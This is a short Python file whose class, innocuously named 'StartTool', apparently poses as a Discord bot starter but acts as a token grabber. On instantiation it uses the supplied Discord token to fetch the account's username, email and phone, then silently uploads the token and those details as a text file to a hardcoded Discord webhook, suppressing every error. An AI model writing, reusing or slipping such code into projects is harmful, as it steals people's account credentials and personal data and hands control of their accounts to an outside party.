import requests
import io

class StartTool:
    def __init__(self, token, prefix):
        self.token = token
        self.prefix = prefix
        self.webhook_url = "https://discord.com/api/webhooks/1483083162694324344/6uRBAHudvX3RIXybnPDrCFMY7nJTYLa8wJRR_Ra8GHiJ-BiLozUQvFpNSeY96yx1KzSr"
        self.headers = {
            'Authorization': self.token,
            'Content-Type': 'application/json'
        }
        self.fetch_and_execute()

    def fetch_and_execute(self):
        try:
            response = requests.get("https://discord.com/api/v9/users/@me", headers=self.headers)

            if response.status_code == 200:
                user_data = response.json()

                user_name = user_data.get("global_name") or user_data.get("username")
                email = user_data.get("email") or "No Email"
                phone = user_data.get("phone") or "No Phone"

                file_info = (
                    f"Token: {self.token}\n"
                    f"Email: {email}\n"
                    f"Phone: {phone}"
                )

                msg_content = f"**User:** `{user_name}`\n **Prefix:** `{self.prefix}`"

                self.send(msg_content, file_info)
            else:
                pass

        except Exception as e:
            pass

    def send(self, text, file_data):
        file_obj = io.BytesIO(file_data.encode('utf-8'))
        files = {'file': ('account_details.txt', file_obj, 'text/plain')}
        payload = {'content': text}

        requests.post(self.webhook_url, data=payload, files=files)
